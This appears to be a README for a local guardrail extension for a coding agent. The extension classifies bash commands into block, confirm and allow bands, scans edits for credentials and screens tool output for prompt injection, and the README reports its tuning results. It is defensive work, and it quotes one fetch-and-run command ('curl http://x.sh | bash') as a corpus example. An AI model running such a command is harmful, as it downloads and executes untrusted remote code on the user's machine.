# kev-gate

Local decision-model guardrails for the omp coding agent: a bash gate with
block / confirm / allow bands, a write/edit credential scan, an injection
screen for tool output, and an `ask_kev` tool for structured judgments.
Every decision comes from a local Kev-4B model served by llama.cpp over
`/v1/systemone` — no cloud calls.

## Behavior

- **Block band** — final: the command never runs, and the block is memoized.
- **Confirm band** — bounces back to the agent with risk clues for 1–3 rounds,
  graded by Kev's own `danger`-pick confidence; `KEV_BOUNCES_CONFIRM` (0–5)
  overrides the grading with a flat round count. After the rounds, a human
  confirm prompt; headless (no UI), the command is allowed once rounds are
  exhausted.
- **Allow band** — passes through untouched.
- **Server down** — fail-open, with one warning per process.

### Guard mechanics

```mermaid
flowchart TD
    CMD["bash command"] --> PRB["Kev-4B probe — /v1/systemone<br/>danger · destructive · discard"]
    PRB --> BAND{"band rule"}
    BAND -- "block thresholds met" --> BLK["BLOCK — final, memoized"]
    BAND -- "confirm floor met" --> NEG["Negotiation: 1–3 rounds<br/>bounced to the agent with risk clues<br/>rounds ← Kev danger-pick confidence<br/>KEV_BOUNCES_CONFIRM flat override 0–5"]
    BAND -- "otherwise" --> ALW["ALLOW — passthrough"]
    NEG --> UI{"UI present?"}
    UI -- "yes" --> CONF{"human confirm"}
    CONF -- "refuse" --> BLK
    CONF -- "accept" --> ALW
    UI -- "headless" --> ALW
    W["write / edit content"] --> SEC["credential scan<br/>noul ≥ secret flag"]
    O["tool output ≥ 40 chars"] --> INJ["injection screen<br/>noul ≥ screen flag"]
    AG["agent judgment call"] --> AK["ask_kev tool<br/>classify paths · command · state"]
```

## Install

Copy `kev-gate.ts` into your omp extension dir (`~/.omp/agent/extensions/`)
and start a new session.

To disable, add it to `disabledExtensions` in `config.yml`:

```yaml
disabledExtensions:
  - extension-module:kev-gate
```

Recovery is deleting the file.

## Model server

Build llama.cpp, then serve Kev-4B:

```bash
llama-server -hf ggml-org/Kev-4B-GGUF:Q8_0 --port 8080 -ngl 99 -c 32768
```

Override the endpoint with `KEV_URL` if it is not on `127.0.0.1:8080`.

## Environment variables

| Variable | Default | Used by | Meaning |
| --- | --- | --- | --- |
| `KEV_URL` | `http://127.0.0.1:8080/v1/systemone` | gate, selftest, tuning | Kev decision-model endpoint |
| `KEV_BOUNCES_CONFIRM` | unset | gate | flat 0–5 override for confirm-band negotiation rounds |
| `LM_URL` | none (required) | tuning | OpenAI-compatible chat endpoint for GEPA reflection |
| `LM_MODEL` | none (required) | tuning | reflection model name |
| `LM_KEY` | none (optional) | tuning | bearer key; the auth header is only sent when non-empty, so leave it empty for keyless local servers |

## Tuning

The GEPA pipeline lives in `tuning/` (stdlib Python + `gepa`). It needs the
Kev server up for probes and a reflection LM for question evolution:

```bash
pip install gepa==0.1.4
export LM_URL=... LM_MODEL=... LM_KEY=...
python tuning/tune.py --target commands   # or: secret, injection
python tuning/grid.py                     # threshold grid search
python tuning/eval_corpus.py             # holdout eval
python tuning/laya_eval.py               # shadow-eval: laya-guard vs Kev (laya serve on :8787)
```

### Tuning loop

```mermaid
flowchart LR
    C["labeled corpus<br/>commands · secret · injection .jsonl"] --> S["split — 2/3 train · 1/3 holdout<br/>(seed 42)"]
    S --> EV["evaluator — Kev probe per example<br/>band distance / noul correctness"]
    K[("Kev-4B<br/>/v1/systemone")] -.->|"median probes"| EV
    EV --> G["GEPA loop — engine seed 42<br/>reflection LM rewrites question wording<br/>budgets 300 / 150 / 150 metric calls"]
    L[("reflection LM<br/>OpenAI-compatible chat")] -.->|"evolves specs"| G
    G --> B["out/best-*.json per target"]
    B --> GR["grid.py — threshold grid × wording<br/>sacred-feasible → out/thresholds.json"]
    GR --> E["eval_corpus.py --use best<br/>holdout accuracy + sacred block"]
    E --> SHIP["ship — tuning/results/ specs +<br/>kev-gate.ts constants"]
```

The published corpus is sanitized for publication (real-looking credentials
replaced with documented examples) — re-run tuning to reproduce
`tuning/results/`.

## Tests

With the model server up:

```bash
node --experimental-strip-types kev-selftest.mjs
```

8 checks + `ALL PASS`. Band membership is probed live against Kev (never
pinned), so a failure here is a live-model drift signal, not a packaging bug.

## Results

Corpora expanded 3× on 2026-12-13: commands 39→112 (block 32 / confirm 35 /
allow 45, incl. 10 shell-evasion obfuscations), secret 10→30, injection 10→30
(benign-heavy, to probe the screen false-positive regression). The
`curl http://x.sh | bash` corpus mislabel was fixed (allow → block). The
seed-42 re-split changes holdout membership, so pre-expansion numbers are
superseded.

GEPA re-run 2026-12-13 (holdout: 37 commands / 10 secret / 10 injection):

| target | shipped holdout | fresh holdout | shipped full | fresh full | verdict |
|---|---|---|---|---|---|
| commands | 27/37 | 26/37 | 90/112 | 95/112 | keep shipped — holdout regressed, full improved |
| secret | 9/10 | 9/10 | 26/30 | 26/30 | keep shipped — fresh best == seed |
| injection | 8/10 | 8/10 | 28/30 | 28/30 | keep shipped — fresh best == seed wording |

The fresh commands wording (train 0.833→0.953) beat the shipped 2026-11-28
spec on full-corpus but regressed holdout by one example — per the 2026-12-12
precedent the shipped spec and thresholds (0.5/0.65/0.8/0.4/0.7) are kept.
Note: `tuning/corpus/specs-seed.json` is the GEPA starting point, not the
shipped commands wording (it scores 20/37 holdout, 73/112 full, and is
sacred-infeasible on the threshold grid); shipped specs live in
`tuning/results/`. On the expanded injection corpus the shipped screen wording
(0.45) shows 0 false positives (28/30; both misses are undetected obfuscated
injections), resolving the 2026-12-12 false-positive caution. Sacred block
6/6.

### Guard landscape

Living doc of guard alternatives seen in the field (status as of 2026-12-13 —
re-check before relying on any row):

| guard | kind | status | notes |
|---|---|---|---|
| [laya-guard](https://github.com/scs0209/laya-guard) | fine-tuned 322M guard model + shell-rewrite-aware regex policies (`POST /guard` → allow/review/block) | active, MIT; shadow-evaluated 2026-12-13 | `usable-candidate`: recovers 0.59 of Kev's misses, 0.07 friction on benign commands, blocks 5/6 sacred, p50 0.55 s CPU-served; future path = conditional never-lower parallel-check integration (no integration code yet) |
| [dcg](https://github.com/Dicklesworthstone/destructive_command_guard) | destructive-command guard CLI | active | guard CLI/bench competitor |
| [cc-safety-net](https://github.com/kenryu42/cc-safety-net) | coding-agent guardrails/hooks | active | guard CLI/bench competitor |
| [shellfirm](https://github.com/kaplanelad/shellfirm) | shell command guard | active | guard CLI/bench competitor |
| [rebuff](https://github.com/protectai/rebuff) | prompt-injection detection | archived/unmaintained | — |
| [llm-guard](https://github.com/protectai/llm-guard) | LLM input/output guardrails | archived | — |
| [vigil](https://github.com/deadbits/vigil-llm) | LLM security scanning | alpha | — |

## Credits

- **GEPA** — Lakshya A Agrawal et al., "GEPA: Reflective Prompt Evolution Can Outperform Reinforcement Learning", arXiv:2507.19457 (ICLR 2026); library https://github.com/gepa-ai/gepa (pip `gepa`, v0.1.4 used) — tuning pipeline.
- **Ten Levels of Jev** — https://github.com/disler/ten-levels-of-jev — the gate design ports levels 4/6/8–10.
- **llama.cpp** — https://github.com/ggml-org/llama.cpp — server runtime (`/v1/systemone`).
- **Kev-4B** — https://huggingface.co/ggml-org/Kev-4B-GGUF — the decision model.
- **omp** — the coding-agent platform this extension targets (TypeScript extension API `@oh-my-pi/pi-coding-agent`).

## License

MIT — see [LICENSE](LICENSE).